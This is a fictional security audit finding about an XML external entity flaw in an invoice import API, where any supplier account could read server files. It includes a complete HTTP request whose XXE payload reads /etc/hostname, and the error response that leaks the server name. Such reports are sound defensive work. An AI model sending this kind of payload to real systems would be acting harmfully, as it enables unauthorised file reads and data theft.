---
finding: OAFS-0030
finding_revision: 1
fictional: true
groups:
  - name: Invoice import
    risk: high
    rationale: >-
      Any supplier with an account could read files from the server, including the
      configuration of the application.
    modifiers:
      - id: exposes-sensitive-data
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/invoices/import, parameter: Request body, role: Supplier}
---

## Technical Details

The application parsed XML received through `POST /api/invoices/import` and resolved an external entity. The entity referred to `file:///etc/hostname`.

```http
POST /api/invoices/import HTTP/1.1
Host: billing.example.com
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE invoice [<!ENTITY ext SYSTEM "file:///etc/hostname">]>
<invoice><reference>&ext;</reference></invoice>
```

The result was an error message that contained the server name: `Unknown reference: billing-app-02`.

The XML was processed by the import module, whose parser used its default settings.
